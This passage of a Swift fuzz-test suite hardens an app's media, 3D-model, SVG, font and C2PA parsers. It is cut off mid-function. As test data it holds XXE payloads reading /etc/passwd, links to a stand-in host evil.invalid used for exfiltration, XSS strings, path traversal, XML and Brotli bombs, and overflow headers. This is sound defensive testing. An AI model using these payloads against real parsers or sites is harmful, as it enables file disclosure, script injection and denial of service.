#if TROVE_VERIFY
import AppKit
import Foundation
import SwiftUI

// MARK: - Suite: v100_s4 (Trove v1.0.0 Stage 4 Swift Hand-Rolled Parser Hardening & Deterministic Fuzz Corpus)

@MainActor
func runV100Stage4HardeningSuite(tempRoot: URL) async -> [E2ECaseResult] {
    let cases: [(String, @MainActor () -> E2ECaseResult)] = [
        ("matroska_ebml_fuzz", { runV100S4MatroskaEBMLFuzzProbe(tempRoot: tempRoot) }),
        ("glb_model_loader_fuzz", { runV100S4GlbModelLoaderFuzzProbe(tempRoot: tempRoot) }),
        ("svg_sanitizer_fuzz", { runV100S4SVGSanitizerFuzzProbe() }),
        ("woff2_font_decoder_fuzz", { runV100S4Woff2FontDecoderFuzzProbe() }),
        ("c2pa_crypto_verifier_fuzz", { runV100S4C2PACryptoVerifierFuzzProbe(tempRoot: tempRoot) }),
        ("window_dealloc_weak_observer_zero_abort", { runV100S4WindowDeallocObserverSafetyProbe() }),
    ]
    return cases.map { name, run in
        if !E2EProbeUtil.matchesCaseFilter(suite: "v100_s4", name: name) {
            return E2EProbeUtil.makeSkippedResult(suite: "v100_s4", name: name)
        }
        return run()
    }
}

// MARK: - Deterministic SplitMix64 PRNG & Byte Mutator

private struct V100S4DetRng {
    private var state: UInt64

    init(seed: UInt64) {
        self.state = seed
    }

    mutating func nextU64() -> UInt64 {
        state = state &+ 0x9E37_79B9_7F4A_7C15
        var z = state
        z = (z ^ (z >> 30)) &* 0xBF58_476D_1CE4_E5B9
        z = (z ^ (z >> 27)) &* 0x94D0_49BB_1331_11EB
        return z ^ (z >> 31)
    }

    mutating func nextInt(_ bound: Int) -> Int {
        guard bound > 0 else { return 0 }
        return Int(nextU64() % UInt64(bound))
    }

    mutating func mutate(_ seed: Data, maxLen: Int = 8192) -> Data {
        var bytes = [UInt8](seed)
        let ops = 1 + nextInt(5)
        let interesting32: [UInt32] = [0, 1, 8, 16, 0xFFFF, 0x7FFF_FFFF, 0x8000_0000, 0xFFFF_FFFF]
        for _ in 0..<ops {
            switch nextInt(7) {
            case 0 where !bytes.isEmpty:
                let i = nextInt(bytes.count)
                bytes[i] ^= UInt8(1 << nextInt(8))
            case 1 where !bytes.isEmpty:
                let i = nextInt(bytes.count)
                bytes[i] = UInt8(nextU64() & 0xFF)
            case 2 where bytes.count > 1:
                bytes.removeLast(bytes.count - nextInt(bytes.count))
            case 3 where bytes.count >= 4:
                let pos = nextInt(bytes.count - 3)
                let v = interesting32[nextInt(interesting32.count)]
                let be = (nextInt(2) == 0)
                if be {
                    bytes[pos] = UInt8((v >> 24) & 0xFF)
                    bytes[pos + 1] = UInt8((v >> 16) & 0xFF)
                    bytes[pos + 2] = UInt8((v >> 8) & 0xFF)
                    bytes[pos + 3] = UInt8(v & 0xFF)
                } else {
                    bytes[pos] = UInt8(v & 0xFF)
                    bytes[pos + 1] = UInt8((v >> 8) & 0xFF)
                    bytes[pos + 2] = UInt8((v >> 16) & 0xFF)
                    bytes[pos + 3] = UInt8((v >> 24) & 0xFF)
                }
            case 4 where bytes.count >= 8:
                let pos = nextInt(bytes.count - 7)
                for k in 0..<8 { bytes[pos + k] = 0xFF }
            case 5 where bytes.count >= 2:
                let s = nextInt(bytes.count)
                let span = min(1 + nextInt(12), bytes.count - s)
                bytes.removeSubrange(s..<(s + span))
            default:
                let add = 1 + nextInt(20)
                for _ in 0..<add where bytes.count < maxLen {
                    bytes.append(UInt8(nextU64() & 0xFF))
                }
            }
        }
        return Data(bytes)
    }
}

private func v100s4AppendBE16(_ out: inout Data, _ v: UInt16) {
    out.append(UInt8((v >> 8) & 0xFF))
    out.append(UInt8(v & 0xFF))
}

private func v100s4AppendBE32(_ out: inout Data, _ v: UInt32) {
    out.append(UInt8((v >> 24) & 0xFF))
    out.append(UInt8((v >> 16) & 0xFF))
    out.append(UInt8((v >> 8) & 0xFF))
    out.append(UInt8(v & 0xFF))
}

private func v100s4AppendBE64(_ out: inout Data, _ v: UInt64) {
    for shift in stride(from: 56, through: 0, by: -8) {
        out.append(UInt8((v >> UInt64(shift)) & 0xFF))
    }
}

private func v100s4AppendLE32(_ out: inout Data, _ v: UInt32) {
    out.append(UInt8(v & 0xFF))
    out.append(UInt8((v >> 8) & 0xFF))
    out.append(UInt8((v >> 16) & 0xFF))
    out.append(UInt8((v >> 24) & 0xFF))
}

// MARK: - 1. MatroskaWebMDecoder EBML Demuxer Fuzz Probe

private func v100s4MakeEBMLElement(idBytes: [UInt8], payload: Data) -> Data {
    var out = Data(idBytes)
    let n = payload.count
    if n < 0x7F {
        out.append(UInt8(0x80 | n))
    } else if n < 0x3FFF {
        out.append(UInt8(0x40 | ((n >> 8) & 0x3F)))
        out.append(UInt8(n & 0xFF))
    } else {
        out.append(UInt8(0x20 | ((n >> 16) & 0x1F)))
        out.append(UInt8((n >> 8) & 0xFF))
        out.append(UInt8(n & 0xFF))
    }
    out.append(payload)
    return out
}

@MainActor
private func runV100S4MatroskaEBMLFuzzProbe(tempRoot: URL) -> E2ECaseResult {
    let t0 = CFAbsoluteTimeGetCurrent()
    let rssBefore = verifyCurrentProcessRssMb()
    let workDir = tempRoot.appendingPathComponent("s4_fuzz_mkv", isDirectory: true)
    try? FileManager.default.createDirectory(at: workDir, withIntermediateDirectories: true)

    // Synthetic structured MKV EBML container with Tracks (H.264/HEVC/AV1/VP9) + SeekHead + Cluster + SimpleBlock
    let ebmlHeader = v100s4MakeEBMLElement(idBytes: [0x1A, 0x45, 0xDF, 0xA3], payload: Data([0x42, 0x86, 0x81, 0x01]))
    var trackBody = Data()
    trackBody.append(v100s4MakeEBMLElement(idBytes: [0xD7], payload: Data([0x01]))) // TrackNumber = 1
    trackBody.append(v100s4MakeEBMLElement(idBytes: [0x83], payload: Data([0x01]))) // TrackType = video
    trackBody.append(v100s4MakeEBMLElement(idBytes: [0x86], payload: Data("V_MPEG4/ISO/AVC".utf8)))
    trackBody.append(v100s4MakeEBMLElement(idBytes: [0x63, 0xA2], payload: Data([0x01, 0x64, 0x00, 0x1F, 0xFF, 0xE1, 0x00, 0x04, 0x67, 0x64, 0x00, 0x1F])))
    var videoBody = Data()
    videoBody.append(v100s4MakeEBMLElement(idBytes: [0xB0], payload: Data([0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF])))
    videoBody.append(v100s4MakeEBMLElement(idBytes: [0xBA], payload: Data([0x04, 0x38])))
    trackBody.append(v100s4MakeEBMLElement(idBytes: [0xE0], payload: videoBody))
    let tracksEl = v100s4MakeEBMLElement(idBytes: [0x16, 0x54, 0xAE, 0x6B], payload: v100s4MakeEBMLElement(idBytes: [0xAE], payload: trackBody))

    // Malicious SeekHead with 8-byte SeekID + UInt64.max SeekPosition
    var seekBody = Data()
    seekBody.append(v100s4MakeEBMLElement(idBytes: [0x53, 0xAB], payload: Data([0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF])))
    seekBody.append(v100s4MakeEBMLElement(idBytes: [0x53, 0xAC], payload: Data([0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF])))
    let seekHead = v100s4MakeEBMLElement(idBytes: [0x11, 0x4D, 0x9B, 0x74], payload: v100s4MakeEBMLElement(idBytes: [0x4D, 0xBB], payload: seekBody))

    // Malformed Xiph / EBML / Fixed laced SimpleBlocks
    var clusterBody = Data()
    clusterBody.append(v100s4MakeEBMLElement(idBytes: [0xE7], payload: Data([0x00, 0x00])))
    // Xiph lacing (flags 0x82 = keyframe + Xiph) with 255 frames & 0xFF run
    clusterBody.append(v100s4MakeEBMLElement(idBytes: [0xA3], payload: Data([0x81, 0x00, 0x00, 0x82, 0xFF] + Array(repeating: UInt8(0xFF), count: 32))))
    // EBML lacing (flags 0x86) with truncated VINT
    clusterBody.append(v100s4MakeEBMLElement(idBytes: [0xA3], payload: Data([0x81, 0x00, 0x00, 0x86, 0x05, 0x00, 0xFF])))
    // Fixed lacing (flags 0x84) with count = 255
    clusterBody.append(v100s4MakeEBMLElement(idBytes: [0xA3], payload: Data([0x81, 0x00, 0x00, 0x84, 0xFF, 0x00, 0x01])))
    let clusterEl = v100s4MakeEBMLElement(idBytes: [0x1F, 0x43, 0xB6, 0x75], payload: clusterBody)

    var segPayload = Data()
    segPayload.append(seekHead)
    segPayload.append(tracksEl)
    segPayload.append(clusterEl)
    let fullMKV = ebmlHeader + v100s4MakeEBMLElement(idBytes: [0x18, 0x53, 0x80, 0x67], payload: segPayload)

    // AV1 track with overflowing LEB128 OBU size
    var av1Track = Data()
    av1Track.append(v100s4MakeEBMLElement(idBytes: [0xD7], payload: Data([0x01])))
    av1Track.append(v100s4MakeEBMLElement(idBytes: [0x83], payload: Data([0x01])))
    av1Track.append(v100s4MakeEBMLElement(idBytes: [0x86], payload: Data("V_AV1".utf8)))
    let av1Block = v100s4MakeEBMLElement(idBytes: [0xA3], payload: Data([0x81, 0x00, 0x00, 0x80, 0x0A, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0x7F]))
    let av1MKV = ebmlHeader + v100s4MakeEBMLElement(
        idBytes: [0x18, 0x53, 0x80, 0x67],
        payload: v100s4MakeEBMLElement(idBytes: [0x16, 0x54, 0xAE, 0x6B], payload: v100s4MakeEBMLElement(idBytes: [0xAE], payload: av1Track))
            + v100s4MakeEBMLElement(idBytes: [0x1F, 0x43, 0xB6, 0x75], payload: av1Block)
    )

    var cases: [Data] = [
        Data(),
        Data([0x1A, 0x45, 0xDF, 0xA3]),
        Data([0x1A, 0x45, 0xDF, 0xA3, 0x00, 0x00, 0x00, 0x00, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF]),
        Data(repeating: 0x00, count: 64),
        Data(repeating: 0xFF, count: 64),
        ebmlHeader + Data([0x18, 0x53, 0x80, 0x67, 0x01, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF]), // unknown-size Segment
        fullMKV,
        av1MKV,
    ]
    var rng = V100S4DetRng(seed: 0xEB31_2026_0001)
    for _ in 0..<44 {
        let base = (rng.nextInt(2) == 0) ? fullMKV : av1MKV
        cases.append(rng.mutate(base, maxLen: 4096))
    }

    var rejectedCount = 0
    let fileURL = workDir.appendingPathComponent("fuzz.mkv")
    for (idx, payload) in cases.enumerated() {
        try? payload.write(to: fileURL, options: .atomic)
        let preview = MatroskaWebMDecoder.probeAndDecodePreview(atPath: fileURL.path, maxKeyframes: 2, maxPixelSize: 128)
        if preview == nil {
            rejectedCount += 1
        }
        if idx % 5 == 0 {
            _ = MatroskaWebMDecoder.decodePosterCGImage(atPath: fileURL.path, maxPixelSize: 128)
        }
    }

    let rssDelta = max(0.0, verifyCurrentProcessRssMb() - rssBefore)
    let passed = !cases.isEmpty && rejectedCount == cases.count && rssDelta < 128.0
    let ms = (CFAbsoluteTimeGetCurrent() - t0) * 1000.0
    return E2ECaseResult(
        suite: "v100_s4",
        name: "matroska_ebml_fuzz",
        passed: passed,
        durationMs: ms,
        detail: "tested=\(cases.count) graceful_nil=\(rejectedCount) rss_delta_mb=\(String(format: "%.1f", rssDelta))",
        metrics: ["cases": cases.count, "graceful_nil": rejectedCount, "rss_delta_mb": rssDelta]
    )
}

// MARK: - 2. GlbModelLoader glTF 2.0 / GLB Fuzz Probe

private func v100s4BuildGLB(json: Data, bin: Data? = nil, overrideTotalLen: UInt32? = nil, overrideJsonLen: UInt32? = nil) -> Data {
    var jPadded = json
    while jPadded.count % 4 != 0 { jPadded.append(0x20) }
    var bPadded = bin ?? Data()
    while bPadded.count % 4 != 0 { bPadded.append(0x00) }

    let total = 12 + 8 + jPadded.count + (bin != nil ? (8 + bPadded.count) : 0)
    var out = Data()
    v100s4AppendLE32(&out, 0x4654_6C67) // "glTF"
    v100s4AppendLE32(&out, 2)
    v100s4AppendLE32(&out, overrideTotalLen ?? UInt32(total))
    v100s4AppendLE32(&out, overrideJsonLen ?? UInt32(jPadded.count))
    v100s4AppendLE32(&out, 0x4E4F_534A) // "JSON"
    out.append(jPadded)
    if bin != nil {
        v100s4AppendLE32(&out, UInt32(bPadded.count))
        v100s4AppendLE32(&out, 0x004E_4942) // "BIN\0"
        out.append(bPadded)
    }
    return out
}

@MainActor
private func runV100S4GlbModelLoaderFuzzProbe(tempRoot: URL) -> E2ECaseResult {
    let t0 = CFAbsoluteTimeGetCurrent()
    let rssBefore = verifyCurrentProcessRssMb()
    let workDir = tempRoot.appendingPathComponent("s4_fuzz_glb", isDirectory: true)
    try? FileManager.default.createDirectory(at: workDir, withIntermediateDirectories: true)

    let validJson = Data("""
    {"asset":{"version":"2.0"},"scene":0,"scenes":[{"nodes":[0]}],"nodes":[{"mesh":0}],"meshes":[{"primitives":[{"attributes":{"POSITION":0}}]}],"buffers":[{"byteLength":36}],"bufferViews":[{"buffer":0,"byteOffset":0,"byteLength":36}],"accessors":[{"bufferView":0,"componentType":5126,"count":3,"type":"VEC3"}]}
    """.utf8)
    var triBin = Data()
    for f: Float in [0, 0, 0, 1, 0, 0, 0, 1, 0] {
        v100s4AppendLE32(&triBin, f.bitPattern)
    }
    let validGLB = v100s4BuildGLB(json: validJson, bin: triBin)

    let cyclicNodesJSON = Data("""
    {"asset":{"version":"2.0"},"scene":0,"scenes":[{"nodes":[0]}],"nodes":[{"children":[1]},{"children":[0]}]}
    """.utf8)
    let overflowAccessorJSON = Data("""
    {"asset":{"version":"2.0"},"scene":0,"scenes":[{"nodes":[0]}],"nodes":[{"mesh":0}],"meshes":[{"primitives":[{"attributes":{"POSITION":0}}]}],"buffers":[{"byteLength":36}],"bufferViews":[{"buffer":0,"byteOffset":9223372036854775800,"byteLength":36,"byteStride":9223372036854775800}],"accessors":[{"bufferView":0,"byteOffset":100,"componentType":5126,"count":1000000000,"type":"VEC3"}]}
    """.utf8)
    let negativeOffsetsJSON = Data("""
    {"asset":{"version":"2.0"},"scene":0,"scenes":[{"nodes":[0]}],"nodes":[{"mesh":0}],"meshes":[{"primitives":[{"attributes":{"POSITION":0},"indices":0,"material":-5}]}],"buffers":[{"byteLength":-10}],"bufferViews":[{"buffer":0,"byteOffset":-4,"byteLength":-1,"byteStride":-8}],"accessors":[{"bufferView":0,"byteOffset":-2,"componentType":5126,"count":-3,"type":"VEC3"}]}
    """.utf8)
    let traversalURIJSON = Data("""
    {"asset":{"version":"2.0"},"scene":0,"scenes":[{"nodes":[0]}],"nodes":[{"mesh":0}],"meshes":[{"primitives":[{"attributes":{"POSITION":0}}]}],"buffers":[{"uri":"../../../etc/passwd","byteLength":36}],"images":[{"uri":"/etc/hosts"}],"bufferViews":[{"buffer":0,"byteOffset":0,"byteLength":36}],"accessors":[{"bufferView":0,"componentType":5126,"count":3,"type":"VEC3"}]}
    """.utf8)
    let dracoJSON = Data("""
    {"asset":{"version":"2.0"},"extensionsRequired":["KHR_draco_mesh_compression"],"extensionsUsed":["KHR_draco_mesh_compression"]}
    """.utf8)

    // Verify unsupported extension detector works accurately on Draco
    let dracoURL = workDir.appendingPathComponent("draco.glb")
    try? v100s4BuildGLB(json: dracoJSON).write(to: dracoURL, options: .atomic)
    let dracoDetected = GlbModelLoader.detectUnsupportedExtension(atPath: dracoURL.path) == "KHR_draco_mesh_compression"
    let dracoRejected = GlbModelLoader.load(from: dracoURL) == nil

    var maliciousCases: [(ext: String, data: Data)] = [
        ("glb", Data()),
        ("glb", Data([0x67, 0x6C, 0x54, 0x46, 0x02, 0x00, 0x00, 0x00])), // truncated header
        ("glb", v100s4BuildGLB(json: validJson, bin: triBin, overrideTotalLen: 0xFFFF_FFFF)),
        ("glb", v100s4BuildGLB(json: validJson, bin: triBin, overrideJsonLen: 0xFFFF_FFFF)),
        ("glb", v100s4BuildGLB(json: cyclicNodesJSON)),
        ("glb", v100s4BuildGLB(json: overflowAccessorJSON, bin: triBin)),
        ("glb", v100s4BuildGLB(json: negativeOffsetsJSON, bin: triBin)),
        ("gltf", traversalURIJSON),
        ("gltf", Data("{not valid json!!!".utf8)),
        ("gltf", Data(repeating: 0x7B, count: 512)), // deep unclosed braces
    ]

    var rng = V100S4DetRng(seed: 0x61B2_2026_0002)
    for _ in 0..<42 {
        maliciousCases.append(("glb", rng.mutate(validGLB, maxLen: 4096)))
    }

    var completed = 0
    for (idx, item) in maliciousCases.enumerated() {
        let u = workDir.appendingPathComponent("fuzz_\(idx).\(item.ext)")
        try? item.data.write(to: u, options: .atomic)
        _ = GlbModelLoader.detectUnsupportedExtension(atPath: u.path)
        _ = GlbModelLoader.load(from: u)
        completed += 1
    }

    // Verify traversal URI never loaded /etc/passwd geometry
    let travURL = workDir.appendingPathComponent("trav.gltf")
    try? traversalURIJSON.write(to: travURL, options: .atomic)
    let travRes = GlbModelLoader.load(from: travURL)
    let travSafe = (travRes == nil || travRes?.vertexCount == 0)

    let rssDelta = max(0.0, verifyCurrentProcessRssMb() - rssBefore)
    let passed = dracoDetected && dracoRejected && travSafe && !maliciousCases.isEmpty && completed == maliciousCases.count && rssDelta < 128.0
    let ms = (CFAbsoluteTimeGetCurrent() - t0) * 1000.0
    return E2ECaseResult(
        suite: "v100_s4",
        name: "glb_model_loader_fuzz",
        passed: passed,
        durationMs: ms,
        detail: "cases=\(completed) draco=\(dracoDetected && dracoRejected) trav_safe=\(travSafe) rss_delta_mb=\(String(format: "%.1f", rssDelta))",
        metrics: ["cases": completed, "draco_rejected": dracoRejected, "rss_delta_mb": rssDelta]
    )
}

// MARK: - 3. SVGSanitizer XXE / XSS / Bomb Fuzz Probe

@MainActor
private func runV100S4SVGSanitizerFuzzProbe() -> E2ECaseResult {
    let t0 = CFAbsoluteTimeGetCurrent()
    let rssBefore = verifyCurrentProcessRssMb()

    // 1. Must-reject fail-closed vectors (XXE, Billion Laughs, NUL byte, deep nesting, <use> cycle/bomb, oversized)
    let deepOpen = String(repeating: "<g>", count: 300)
    let deepClose = String(repeating: "</g>", count: 300)
    let useCycle = """
    <svg xmlns="http://www.w3.org/2000/svg"><defs><g id="a"><use href="#b"/></g><g id="b"><use href="#a"/></g></defs><use href="#a"/></svg>
    """
    var useBomb = "<svg xmlns=\"http://www.w3.org/2000/svg\"><defs><rect id=\"u0\" width=\"1\" height=\"1\"/>"
    for level in 1...10 {
        useBomb += "<g id=\"u\(level)\"><use href=\"#u\(level - 1)\"/><use href=\"#u\(level - 1)\"/></g>"
    }
    useBomb += "</defs><use href=\"#u10\"/></svg>"

    let mustReject: [Data] = [
        Data(),
        Data("<!DOCTYPE svg SYSTEM \"file:///etc/passwd\"><svg xmlns=\"http://www.w3.org/2000/svg\"/>".utf8),
        Data("<!DOCTYPE svg [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><svg>&xxe;</svg>".utf8),
        Data("<!DOCTYPE svg [<!ENTITY lol \"lol\"><!ENTITY lol2 \"&lol;&lol;\">]><svg>&lol2;</svg>".utf8),
        Data("<!DOCTYPE svg PUBLIC \"-//W3C//DTD SVG 1.1//EN\" \"http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd\" [<!ENTITY % evil SYSTEM \"http://evil.invalid/a.dtd\">]><svg/>".utf8),
        Data("<svg xmlns=\"http://www.w3.org/2000/svg\">\0<rect/></svg>".utf8),
        Data("<svg xmlns=\"http://www.w3.org/2000/svg\">\(deepOpen)<rect/>\(deepClose)</svg>".utf8),
        Data(useCycle.utf8),
        Data(useBomb.utf8),
        Data("<html><body>not svg</body></html>".utf8),
        Data("<svg><unclosed".utf8),
        Data([0xFF, 0xFE, 0x00, 0x00, 0xFF, 0xFF]), // corrupt UTF-16
    ]

    var rejectFailures = 0
    for bad in mustReject {
        if SVGSanitizer.sanitize(bad) != nil {
            rejectFailures += 1
        }
    }
    // Oversized input check against custom maxBytes
    let overCap = Data(("<svg xmlns=\"http://www.w3.org/2000/svg\">" + String(repeating: "a", count: 4096) + "</svg>").utf8)
    if SVGSanitizer.sanitize(overCap, maxBytes: 1024) != nil {
        rejectFailures += 1
    }

    // 2. XSS / exfiltration payloads: either rejected or stripped of ALL dangerous constructs
    let xssPayloads: [String] = [
        "<svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert(1)\"><script>alert(2)</script><rect width=\"10\" height=\"10\"/></svg>",
        "<svg xmlns=\"http://www.w3.org/2000/svg\"><a href=\"javascript:alert(1)\"><rect width=\"10\" height=\"10\"/></a></svg>",
        "<svg xmlns=\"http://www.w3.org/2000/svg\"><image href=\"https://evil.invalid/exfil.png\"/><rect width=\"10\" height=\"10\"/></svg>",
        "<svg xmlns=\"http://www.w3.org/2000/svg\"><style>rect{fill:url(https://evil.invalid/a);background:expression(alert(1))}</style><rect width=\"10\" height=\"10\"/></svg>",
        "<svg xmlns=\"http://www.w3.org/2000/svg\"><foreignObject><body xmlns=\"http://www.w3.org/1999/xhtml\"><script>evil()</script></body></foreignObject><circle r=\"5\"/></svg>",
        "<?xml-stylesheet type=\"text/xsl\" href=\"https://evil.invalid/x.xsl\"?><svg xmlns=\"http://www.w3.org/2000/svg\"><rect width=\"8\" height=\"8\"/></svg>",
    ]
    var xssLeaks = 0
    for raw in xssPayloads {
        if let clean = SVGSanitizer.sanitize(Data(raw.utf8)),
           let text = String(data: clean, encoding: .utf8)?.lowercased()
        {
            for forbidden in ["<script", "javascript:", "onload=", "evil.invalid", "foreignobject", "expression("] {
                if text.contains(forbidden) {
                    xssLeaks += 1
                }
            }
        }
    }

    // 3. 40 deterministic mutations of a valid W3C SVG + Adobe Illustrator namespace DOCTYPE
    let benignSvg = Data("""
    <?xml version="1.0" encoding="utf-8"?>
    <!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd" [
      <!ENTITY ns_svg "http://www.w3.org/2000/svg">
    ]>
    <svg xmlns="&ns_svg;" viewBox="0 0 64 64"><g><circle cx="32" cy="32" r="24" fill="#38BDF8"/></g></svg>
    """.utf8)
    let benignOk = SVGSanitizer.sanitize(benignSvg) != nil

    var rng = V100S4DetRng(seed: 0x5761_2026_0003)
    var mutCount = 0
    for _ in 0..<40 {
        let mut = rng.mutate(benignSvg, maxLen: 4096)
        _ = SVGSanitizer.sanitize(mut, maxBytes: 16 * 1024)
        mutCount += 1
    }

    let totalCases = mustReject.count + 1 + xssPayloads.count + 1 + mutCount
    let rssDelta = max(0.0, verifyCurrentProcessRssMb() - rssBefore)
    let passed = benignOk && rejectFailures == 0 && xssLeaks == 0 && !mustReject.isEmpty && !xssPayloads.isEmpty && rssDelta < 128.0
    let ms = (CFAbsoluteTimeGetCurrent() - t0) * 1000.0
    return E2ECaseResult(
        suite: "v100_s4",
        name: "svg_sanitizer_fuzz",
        passed: passed,
        durationMs: ms,
        detail: "cases=\(totalCases) benign_ok=\(benignOk) reject_fails=\(rejectFailures) xss_leaks=\(xssLeaks)",
        metrics: ["cases": totalCases, "reject_failures": rejectFailures, "xss_leaks": xssLeaks]
    )
}

// MARK: - 4. Woff2FontDecoder Brotli & SFNT Fuzz Probe

private func v100s4BuildWoff2Header(
    flavor: UInt32 = 0x0001_0000,
    length: UInt32 = 64,
    numTables: UInt16 = 1,
    reserved: UInt16 = 0,
    totalCompressedSize: UInt32 = 8,
    body: Data = Data()
) -> Data {
    var out = Data()
    v100s4AppendBE32(&out, Woff2FontDecoder.woff2Magic) // "wOF2"
    v100s4AppendBE32(&out, flavor)
    v100s4AppendBE32(&out, length)
    v100s4AppendBE16(&out, numTables)
    v100s4AppendBE16(&out, reserved)
    v100s4AppendBE32(&out, 256) // totalSfntSize
    v100s4AppendBE32(&out, totalCompressedSize)
    v100s4AppendBE16(&out, 1) // majorVersion
    v100s4AppendBE16(&out, 0) // minorVersion
    v100s4AppendBE32(&out, 0) // metaOffset
    v100s4AppendBE32(&out, 0) // metaLength
    v100s4AppendBE32(&out, 0) // metaOrigLength
    v100s4AppendBE32(&out, 0) // privOffset
    v100s4AppendBE32(&out, 0) // privLength
    out.append(body)
    return out
}

@MainActor
private func runV100S4Woff2FontDecoderFuzzProbe() -> E2ECaseResult {
    let t0 = CFAbsoluteTimeGetCurrent()
    let rssBefore = verifyCurrentProcessRssMb()

    let selfTest = Woff2FontDecoder.verifyRoundTripSelfTest()

    // Craft a Brotli-compressed payload with malformed transformed `glyf` header (numGlyphs = 65535, huge stream sizes)
    var badGlyf = Data()
    v100s4AppendBE32(&badGlyf, 0) // version
    v100s4AppendBE16(&badGlyf, 0xFFFF) // numGlyphs = 65535
    v100s4AppendBE16(&badGlyf, 0) // indexFormat
    for _ in 0..<7 { v100s4AppendBE32(&badGlyf, 0x0100_0000) } // 7 huge substream sizes
    let compressedBadGlyf = Woff2FontDecoder.compressBrotli(badGlyf) ?? Data([0x0B, 0x00, 0x80, 0x00])

    // WOFF2 table directory: tagIndex=10 (`glyf`, transformed ver 0), origLen=36, transformLen=36
    var glyfDir = Data([10, 36, 36])
    glyfDir.append(compressedBadGlyf)
    let woff2BadGlyf = v100s4BuildWoff2Header(
        length: UInt32(48 + glyfDir.count),
        numTables: 1,
        totalCompressedSize: UInt32(compressedBadGlyf.count),
        body: glyfDir
    )

    // Brotli expansion bomb: 2 MiB of zeroes compressed to a few bytes, decoded with tiny expectedHint
    let brotliBomb = Woff2FontDecoder.compressBrotli(Data(repeating: 0, count: 2 * 1024 * 1024)) ?? Data()

    var badCases: [Data] = [
        Data(),
        Data("wOF2".utf8),
        v100s4BuildWoff2Header(length: 48, numTables: 0, totalCompressedSize: 1),
        v100s4BuildWoff2Header(length: 48, numTables: 65535, totalCompressedSize: 1),
        v100s4BuildWoff2Header(length: 48, numTables: 1, reserved: 1, totalCompressedSize: 1),
        v100s4BuildWoff2Header(length: 0xFFFF_FFFF, numTables: 1, totalCompressedSize: 1),
        v100s4BuildWoff2Header(length: 64, numTables: 1, totalCompressedSize: 0xFFFF_FFFF, body: Data(repeating: 0, count: 16)),
        // UIntBase128 invalid leading 0x80 & >5-byte overflow
        v100s4BuildWoff2Header(length: 64, numTables: 1, totalCompressedSize: 4, body: Data([0x01, 0x80, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00])),
        v100s4BuildWoff2Header(length: 64, numTables: 1, totalCompressedSize: 4, body: Data([0x01, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00])),
        // Malformed TTC collection (`ttcf`) claiming 250 fonts (> 128 cap)
        v100s4BuildWoff2Header(flavor: Woff2FontDecoder.ttcfMagic, length: 64, numTables: 1, totalCompressedSize: 4, body: Data([0x01, 0x04, 0x00, 0x01, 0x00, 0x00, 0xFA, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00])),
        // Malformed transformed `loca` with non-zero transformLength (violates WOFF2 spec -> must reject)
        v100s4BuildWoff2Header(length: 64, numTables: 1, totalCompressedSize: 4, body: Data([11, 16, 8, 0x0B, 0x00, 0x80, 0x00, 0, 0, 0, 0, 0, 0, 0, 0, 0])),
        woff2BadGlyf,
        v100s4BuildWoff2Header(length: UInt32(48 + 2 + brotliBomb.count), numTables: 1, totalCompressedSize: UInt32(brotliBomb.count), body: Data([0x01, 0x10]) + brotliBomb),
    ]

    var rng = V100S4DetRng(seed: 0x00FF_2026_0004)
    for _ in 0..<40 {
        badCases.append(rng.mutate(woff2BadGlyf, maxLen: 2048))
    }

    var rejectedCount = 0
    for payload in badCases {
        _ = Woff2FontDecoder.isWoff2(payload)
        let decoded = Woff2FontDecoder.decodeWOFF2(payload)
        if decoded == nil {
            rejectedCount += 1
        }
        _ = Woff2FontDecoder.decompressBrotli(payload, expectedHint: 256)
    }

    let rssDelta = max(0.0, verifyCurrentProcessRssMb() - rssBefore)
    let passed = selfTest.ok && !badCases.isEmpty && rejectedCount == badCases.count && rssDelta < 128.0
    let ms = (CFAbsoluteTimeGetCurrent() - t0) * 1000.0
    return E2ECaseResult(
        suite: "v100_s4",
        name: "woff2_font_decoder_fuzz",
        passed: passed,
        durationMs: ms,
        detail: "self_test=\(selfTest.ok) cases=\(badCases.count) rejected=\(rejectedCount) rss_delta_mb=\(String(format: "%.1f", rssDelta))",
        metrics: ["cases": badCases.count, "rejected": rejectedCount, "self_test_ok": selfTest.ok]
    )
}

// MARK: - 5. C2PACryptoVerifier JUMBF / CBOR / COSE_Sign1 / ASN.1 Fuzz Probe

private func v100s4MakePNGWithCaBX(_ cabx: Data) -> Data {
    var out = Data([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A])
    v100s4AppendBE32(&out, UInt32(cabx.count))
    out.append(Data("caBX".utf8))
    out.append(cabx)
    v100s4AppendBE32(&out, 0) // CRC placeholder
    return out
}

@MainActor
private func runV100S4C2PACryptoVerifierFuzzProbe(tempRoot: URL) -> E2ECaseResult {
    let t0 = CFAbsoluteTimeGetCurrent()
    let rssBefore = verifyCurrentProcessRssMb()
    let workDir = tempRoot.appendingPathComponent("s4_fuzz_c2pa", isDirectory: true)
    try? FileManager.default.createDirectory(at: workDir, withIntermediateDirectories: true)

    // Regression tests for XLBox `size32 == 1` + `boxSize = UInt64.max` / `Int.max` (previously SIGTRAP!)
    var bmffXLMax = Data()
    v100s4AppendBE32(&bmffXLMax, 12)
    bmffXLMax.append(Data("ftyp".utf8))
    bmffXLMax.append(Data("heic".utf8))
    v100s4AppendBE32(&bmffXLMax, 1) // XLBox
    bmffXLMax.append(Data("uuid".utf8))
    v100s4AppendBE64(&bmffXLMax, UInt64.max)
    bmffXLMax.append(Data(repeating: 0xAA, count: 24))

    var bmffXLIntMax = Data()
